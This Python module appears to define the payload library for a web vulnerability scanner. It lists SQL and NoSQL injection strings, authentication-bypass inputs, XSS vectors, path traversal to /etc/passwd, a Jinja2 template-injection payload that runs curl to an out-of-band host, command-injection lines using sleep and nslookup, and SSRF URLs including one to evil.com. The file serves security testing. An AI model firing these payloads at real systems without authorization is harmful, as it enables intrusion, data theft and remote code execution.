import uuid

# A centralized and organized structure for all scanner payloads.
PAYLOADS = {
    # Payloads designed to trigger a database error message.
    "sqli_error": [
        "'", "\"", "`", "');", "--", "#", "/*",
        "' OR 1=1 --", "' OR '1'='1", "') OR ('1'='1--"
    ],

    # Payloads for boolean-based blind SQLi detection.
    "sqli_boolean": [
        {"true": "' OR 1=1--", "false": "' OR 1=2--"},
        {"true": " OR 1=1--", "false": " OR 1=2--"},
        {"true": "') OR ('1'='1", "false": "') OR ('1'='2"},
        {"true": "' AND 'x'='x", "false": "' AND 'x'='y"},
        {"true": " AND 1=1", "false": " AND 1=2"},
        {"true": "' RLIKE (SELECT (CASE WHEN (1=1) THEN 1 ELSE 0x28 END)) --", "false": "' RLIKE (SELECT (CASE WHEN (1=2) THEN 1 ELSE 0x28 END)) --"}
    ],

    # NEW: A dedicated list for authentication bypass payloads.
    "sqli_auth_bypass": [
        "' OR '1'='1' -- ",
        "'' OR '1'='1' -- ", # The exact payload from your curl command
        "\" OR \"1\"=\"1\" -- ",
        "admin' OR '1'='1' -- ",
        "' OR 1=1-- ",
        "' OR 'x'='x' -- ",
        "' or 1=1#"
    ],

    # Payloads designed to cause a time delay if the query is executed.
    "sqli_time": [
        "'; SELECT PG_SLEEP(10)--",                # PostgreSQL
        "' AND (SELECT 1 FROM (SELECT(SLEEP(10)))a)--", # MySQL/MariaDB
        "' OR BENCHMARK(20000000,MD5('1'))--",     # MySQL (CPU intensive alternative)
        "'; WAITFOR DELAY '0:0:10'--",             # SQL Server
        "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',10);--" # Oracle
    ],
    
    # Payloads for NoSQL Injection, often targeting operators
    "nosql_injection": [
        {"$ne": "1"}, {"$gt": ""}, "[$ne]", "[$gt]", "'; return true; //", "true", "1"
    ],

    # A variety of contexts to test for reflected Cross-Site Scripting.
    "xss": [
        "<script>alert('AwavsXSS')</script>", "<img src=x onerror=alert('AwavsXSS')>",
        "<svg/onload=alert('AwavsXSS')//>", "\" onmouseover=alert('AwavsXSS') \"",
        "' onmouseover=alert('AwavsXSS') '", "javascript:alert('AwavsXSS')",
        "<details/open/ontoggle=alert('AwavsXSS')>"
    ],

    # Payloads for testing path traversal vulnerabilities.
    "path_traversal": [
        "../../../../etc/passwd", "..\\..\\..\\..\\windows\\win.ini", "/etc/hosts"
    ],

    # Payloads for Server-Side Template Injection (SSTI)
    "ssti_generic": ["{{7*7}}", "${7*7}"],
    "ssti_oob": ["{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('curl http://{oob_domain}').read() }}"], # Jinja2/Flask

    # Payloads for OS Command Injection
    "command_injection_time": ["| sleep 10", "; sleep 10", "& sleep 10", "&& sleep 10"],
    "command_injection_oob": ["| nslookup {oob_domain}", "; nslookup {oob_domain}", "& nslookup {oob_domain}"],

    # Payloads for Advanced SSRF, including filter bypasses
    "ssrf_advanced": [
        "http://{oob_domain}",                  # Basic
        "http://127.0.0.1:{oob_port}",           # Localhost
        "http://localhost:{oob_port}",
        "http://[::]:{oob_port}",                # IPv6 Localhost
        "http://0.0.0.0:{oob_port}",
        "http://127.1:{oob_port}",               # Alternative IP representation
        "http://127.0.0.1.nip.io:{oob_port}",    # DNS wildcard service
        "file:///etc/passwd",
        "ftp://user:pass@evil.com/",
        "gopher://{oob_domain}/",
    ]
}

def generate_stored_xss_probe() -> str:
    """Generates a unique, non-executable probe for detecting Stored XSS."""
    return f"AWAVS_STORED_XSS_PROBE_{uuid.uuid4().hex}"